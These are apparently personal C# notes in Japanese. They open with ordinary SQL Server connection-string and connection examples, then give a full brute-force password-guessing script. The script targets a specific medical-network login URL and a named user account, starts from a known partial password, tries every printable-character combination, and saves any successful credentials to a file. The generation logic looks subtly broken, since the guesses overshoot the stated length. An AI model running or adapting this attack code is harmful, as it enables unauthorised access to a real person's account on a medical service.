### クラス
<pre>
using Microsoft.Data.SqlClient;
</pre>

### 接続文字列作成
<pre>
// case1
// ハードコーディング
string connectionString = "Server=YOUR_SERVER_NAME;Database=YOUR_DATABASE_NAME;User Id=YOUR_USERNAME;Password=YOUR_PASSWORD;";

// case2
// sqlConnectionStringBuilder を使用
var builder = new SqlConnectionStringBuilder
{
DataSource = "YOUR_SERVER_NAME",
InitialCatalog = "YOUR_DATABASE_NAME",
UserID = "YOUR_USERNAME",
Password = "YOUR_PASSWORD"
};

// 接続文字列を取得
string connectionString = builder.ConnectionString;
</pre>

### DB接続
<pre>
// case1
using (SqlConnection connection = new SqlConnection(connectionString))
{
connection.Open(); // DB接続
            
// DBに対する処理

connection.Close(); // DB接続解除

}
</pre>

### DB接続
<pre>
using System;
using System.Net.Http;
using System.Collections.Generic;
using System.Text;
using System.Threading.Tasks;
using System.IO;

class LoginTest
{
    private static readonly HttpClientHandler handler = new HttpClientHandler
    {
        AllowAutoRedirect = true  // リダイレクトを自動で処理
    };
    private static readonly HttpClient client = new HttpClient(handler);
    private static readonly string loginUrl = "https://grapps.medicalnetwork.co.jp/accounts/login/"; // ログインページのURL

    // ログイン試行を行うメソッド
    public static async Task<bool> TryLoginAsync(string username, string password)
    {
        var loginData = new Dictionary<string, string>
        {
            { "username", username },
            { "password", password }
        };

        var content = new FormUrlEncodedContent(loginData);

        // POSTリクエストを送信
        var response = await client.PostAsync(loginUrl, content);

        // ログイン成功かどうかを判定（URLが変わったかどうか）
        if (response.IsSuccessStatusCode)
        {
            Uri currentUrl = response.RequestMessage.RequestUri;

            // ログイン成功時はURLがログインページ（https://grapps.medicalnetwork.co.jp/accounts/login/）ではなくなる
            if (currentUrl.ToString() != loginUrl)
            {
                return true;  // ログイン成功
            }
        }
        return false;  // ログイン失敗
    }

    // パスワードの全ての組み合わせを生成するメソッド
    public static IEnumerable<string> GeneratePasswords(string charset, string partialPassword, int minLength, int maxLength)
    {
        int partialLength = partialPassword.Length;

        // 部分的に既に分かっているパスワードがある場合、それ以降の部分だけ試行する
        if (partialLength > 0)
        {
            // 残りの部分だけ試行する
            for (int length = partialLength; length <= maxLength; length++)
            {
                // 長さがlengthの全パスワードを生成
                foreach (var password in GetCombinations(charset, length, partialPassword))
                {
                    yield return password;
                }
            }
        }
        else
        {
            // 既に判明していない場合、すべての組み合わせを試行する
            for (int length = minLength; length <= maxLength; length++)
            {
                foreach (var password in GetCombinations(charset, length, ""))
                {
                    yield return password;
                }
            }
        }
    }

    // 指定したcharsetとlengthに基づいてパスワードの全組み合わせを生成
    private static IEnumerable<string> GetCombinations(string charset, int length, string prefix)
    {
        var buffer = new char[length];
        int charsetLength = charset.Length;

        // 初期値をセット
        for (int i = 0; i < length; i++)
        {
            buffer[i] = charset[0];
        }

        // すべての組み合わせを試行
        while (true)
        {
            string currentPassword = prefix + new string(buffer);
            yield return currentPassword;

            int i = length - 1;
            while (i >= 0)
            {
                if (buffer[i] < charset[charsetLength - 1])
                {
                    buffer[i] = charset[charset.IndexOf(buffer[i]) + 1];
                    break;
                }
                else
                {
                    buffer[i] = charset[0];
                    i--;
                }

                if (i < 0)
                {
                    yield break;
                }
            }
        }
    }

    // ログイン試行を繰り返すメソッド
    public static async Task RunTestsAsync(string username, string partialPassword, int minPasswordLength, int maxPasswordLength)
    {
        // 使用する文字セット（すべての半角文字）
        string charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~";

        int attemptCount = 0;

        // パスワードを指定された長さ範囲で生成して試行
        foreach (var password in GeneratePasswords(charset, partialPassword, minPasswordLength, maxPasswordLength))
        {
            attemptCount++;
            bool success = await TryLoginAsync(username, password);
            if (success)
            {
                Console.WriteLine($"成功: {username} / {password}");
                // 成功したIDとパスワードをテキストファイルに出力
                File.AppendAllText("login_success.txt", $"{username} / {password}\n");
                break;  // 成功した時点で終了
            }
            else
            {
                Console.WriteLine($"失敗: {username} / {password} ({attemptCount}回目)");
            }
        }
    }

    static async Task Main(string[] args)
    {
        string username = "terazaki";      // 1つのユーザー名を指定
        string partialPassword = "SuiRuka";     // 判明しているパスワードの一部
        int minPasswordLength = 15;         // パスワードの最小長さ
        int maxPasswordLength = 15;         // パスワードの最大長さ

        // テストを開始
        await RunTestsAsync(username, partialPassword, minPasswordLength, maxPasswordLength);
    }
}
</pre>